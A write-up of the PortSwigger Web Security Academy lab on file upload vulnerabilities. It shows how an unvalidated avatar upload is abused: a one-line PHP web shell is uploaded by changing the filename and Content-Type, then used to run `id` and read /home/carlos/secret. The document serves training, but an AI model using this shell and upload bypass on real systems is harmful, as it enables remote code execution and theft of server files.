# Lab 1: Remote Code Execution via Web Shell Upload

**Platform:** PortSwigger Web Security Academy

**Category:** File Upload Vulnerabilities (APPRENTICE)

<img width="988" height="183" alt="image" src="https://github.com/user-attachments/assets/682b2a4f-51e7-4779-b7c5-a299d62d1bb0" />


## Lab Description

This lab contains a vulnerable image upload function. It doesn't perform any validation on the files users upload before storing them on the server's filesystem.

To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file /home/carlos/secret. Submit this secret using the button provided in the lab banner.

You can log in to your own account using the following credentials: wiener:peter 

## Steps

### 1. Finding the File Upload Functionality

First, I logged in to my account using the provided credentials:

```text
Username: wiener
Password: peter
```

After logging in, I navigated to the account page and found the Upload your avatar functionality.

I uploaded any image and intercepted the upload request using Burp Suite to inspect and modify it.

### 2. Uploading a PHP Web Shell

After intercepting the request, I modified the filename and Content-Type header to upload a PHP file instead of an image.

**Modified filename:**

```
filename="shell1.php"
```

**Modified Content-Type:**

```
Content-Type: application/x-httpd-php
```

Then, I replaced the original image content with the following PHP web shell:

```
<?php system($_GET['cmd']); ?>
```

This script takes a command from the cmd URL parameter and executes it using PHP's system() function.

The modified request was forwarded to the server.

**Server Response:**

```
HTTP/2 200 OK
....
The file avatars/shell1.php has been uploaded.
```

The response confirmed that the PHP file was successfully uploaded.

<img width="1177" height="441" alt="image" src="https://github.com/user-attachments/assets/c32b018c-cad9-4848-b4b6-f300023eda95" />



<img width="1171" height="468" alt="image" src="https://github.com/user-attachments/assets/53c41bd9-6a46-442f-8f94-a6ab2e5ef83d" />


### 3. Accessing the Uploaded Web Shell

After uploading the file, I returned to my profile page and opened my profile picture in a new tab.

<img width="1297" height="992" alt="image" src="https://github.com/user-attachments/assets/e895ab03-942b-4c4f-94a9-b137df3a0d17" />


I modified the URL to:

```
/files/avatars/shell1.php?cmd=id
```

The server executed the PHP code and returned the output of the id command.

This confirmed that the uploaded PHP file was being executed by the server, resulting in Remote Code Execution (RCE).

<img width="1256" height="117" alt="image" src="https://github.com/user-attachments/assets/81d701f1-a87f-44b6-b905-5f5ba4d6591d" />

### 4. Retrieving the Secret

Since the web shell allowed me to execute system commands, I used the cat command to read the target file:

```
cat /home/carlos/secret
```

I passed the command through the `cmd` parameter:

```text
https://[your_id].web-security-academy.net/files/avatars/shell1.php?cmd=cat+/home/carlos/secret
```

The server returned the contents of the secret file.

<img width="1332" height="197" alt="image" src="https://github.com/user-attachments/assets/b9a52c81-cdc6-4a0a-bd71-6179f79ef295" />


Finally, I copied the returned secret and submitted it using the Submit solution button in the lab banner.

Alhamdulillah, the lab was solved successfully!

<img width="1785" height="470" alt="image" src="https://github.com/user-attachments/assets/751a7971-3246-4477-86b2-13b84ec3b7f9" />


---

**Lab Link:** [Open the lab](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload)

See you in the next lab solution, In sha Allah!

سبحانك اللهم وبحمدك، أشهد أن لا إله إلا أنت، أستغفرك وأتوب إليك.
